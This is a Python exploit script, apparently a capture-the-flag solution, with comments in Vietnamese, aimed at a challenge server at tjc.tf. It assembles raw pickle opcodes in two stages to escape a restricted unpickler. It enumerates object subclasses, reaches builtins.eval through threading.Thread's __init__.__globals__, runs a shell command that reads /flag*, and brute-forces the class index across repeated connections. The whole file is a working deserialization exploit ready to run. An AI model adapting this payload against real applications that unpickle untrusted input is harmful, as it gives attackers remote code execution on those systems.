import base64
import socket
import re
import ast

class PickleBuilder:
    def __init__(self):
        self.buf = b'\x80\x04' # Protocol 4
        
    def GLOBAL(self, module, name):
        self.buf += b'c' + module.encode() + b'\n' + name.encode() + b'\n'
        
    def STRING(self, s):
        self.buf += b'V' + s.encode() + b'\n'
        
    def INT(self, i):
        self.buf += b'I' + str(i).encode() + b'\n'
        
    def TUPLE(self, size):
        if size == 1: self.buf += b'\x85'
        elif size == 2: self.buf += b'\x86'
        elif size == 3: self.buf += b'\x87'
        else: raise Exception("Tuple size error")
        
    def REDUCE(self):
        self.buf += b'R'
        
    def PUT(self, i):
        self.buf += b'p' + str(i).encode() + b'\n'
        
    def GET(self, i):
        self.buf += b'g' + str(i).encode() + b'\n'
        
    def EMPTY_TUPLE(self):
        self.buf += b')'
        
    def STOP(self):
        self.buf += b'.'

def build_stage1():
    p = PickleBuilder()
    p.GLOBAL('builtins', 'getattr')
    p.GLOBAL('builtins', 'str')
    p.STRING('__bases__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(0)

    p.GLOBAL('builtins', 'getattr')
    p.GLOBAL('builtins', 'tuple')
    p.STRING('__getitem__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(1)

    p.GET(1)
    p.GET(0)
    p.INT(0)
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(2)

    p.GLOBAL('builtins', 'getattr')
    p.GET(2)
    p.STRING('__subclasses__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(3)

    p.GET(3)
    p.EMPTY_TUPLE()
    p.REDUCE()
    p.STOP()
    return p.buf

def build_stage2(target_index):
    p = PickleBuilder()
    p.GLOBAL('builtins', 'getattr')
    p.GLOBAL('builtins', 'str')
    p.STRING('__bases__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(0)

    p.GLOBAL('builtins', 'getattr')
    p.GLOBAL('builtins', 'tuple')
    p.STRING('__getitem__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(1)

    p.GET(1)
    p.GET(0)
    p.INT(0)
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(2)

    p.GLOBAL('builtins', 'getattr')
    p.GET(2)
    p.STRING('__subclasses__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(3)

    p.GET(3)
    p.EMPTY_TUPLE()
    p.REDUCE()
    p.PUT(4) 

    p.GLOBAL('builtins', 'getattr')
    p.GLOBAL('builtins', 'list')
    p.STRING('__getitem__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(13)

    p.GET(13) 
    p.GET(4)   
    p.INT(target_index)
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(5) 

    p.GLOBAL('builtins', 'getattr')
    p.GET(5)
    p.STRING('__init__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(6) 

    p.GLOBAL('builtins', 'getattr')
    p.GET(6)
    p.STRING('__globals__')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(7) 

    p.GLOBAL('builtins', 'getattr')
    p.GLOBAL('builtins', 'dict')
    p.STRING('get')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(8) 

    p.GET(8)
    p.GET(7)
    p.STRING('sys')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(9) 

    p.GLOBAL('builtins', 'getattr')
    p.GET(9)
    p.STRING('modules')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(10) 

    p.GET(8)
    p.GET(10)
    p.STRING('builtins')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(11) 

    p.GLOBAL('builtins', 'getattr')
    p.GET(11)
    p.STRING('eval')
    p.TUPLE(2)
    p.REDUCE()
    p.PUT(12) 

    p.GET(12)
    p.STRING("list(__import__('os').popen('cat /flag*').read())")
    p.TUPLE(1)
    p.REDUCE()
    p.STOP()
    return p.buf

def exploit():
    HOST, PORT = 'tjc.tf', 31420

    print("[*] Stage 1: Dò tìm index tham chiếu của class threading.Thread...")
    s1 = socket.socket()
    s1.connect((HOST, PORT))
    s1.recv(4096)
    
    payload1 = build_stage1()
    s1.sendall(base64.b64encode(payload1) + b'\n')
    
    res1 = b''
    while True:
        chunk = s1.recv(4096)
        if not chunk: break
        res1 += chunk
    s1.close()

    output1 = res1.decode('utf-8', errors='ignore')
    list_str = output1[output1.find('['):]
    class_names = re.findall(r"<class '(.*?)'>", list_str)
    
    target = 'threading.Thread'
    if target not in class_names:
        print("[-] Không tìm thấy threading.Thread!")
        return
        
    index = class_names.index(target)
    print(f"[+] Tham chiếu '{target}' tại index: {index}")

    print("\n[*] Stage 2: Kích hoạt Brute-force chống nhiễu GC...")
    
    # Quét lùi 20 index và tiến 5 index để đề phòng GC làm lệch danh sách
    start_idx = max(0, index - 20)
    end_idx = index + 5
    
    for i in range(start_idx, end_idx):
        print(f" -> Đang thử kết nối với index {i}...  ", end="\r")
        s2 = socket.socket()
        s2.connect((HOST, PORT))
        s2.recv(4096)
        
        payload2 = build_stage2(i)
        s2.sendall(base64.b64encode(payload2) + b'\n')
        
        res2 = b''
        while True:
            chunk = s2.recv(4096)
            if not chunk: break
            res2 += chunk
        s2.close()

        output2 = res2.decode('utf-8', errors='ignore')
        
        # Nếu không dính lỗi mà có chữ Result -> Thành công bypass và thực thi lệnh
        if "Result:" in output2:
            print(f"\n\n[+] BINGO! Xâm nhập thành công tại Index {i}!")
            match = re.search(r"Result: (\[.*?\])", output2)
            if match:
                try:
                    char_list = ast.literal_eval(match.group(1))
                    flag = "".join(char_list).strip()
                    print(f"\nFlag: {flag}")
                    return
                except:
                    print("\nOutput bị lỗi khi parse:", output2)
            else:
                print("\nOutput raw:", output2)
            return

    print("\n\n[-] Quét trượt mục tiêu. Server vừa có biến động bộ nhớ lớn, bạn thử chạy lại script nhé!")

if __name__ == '__main__':
    exploit()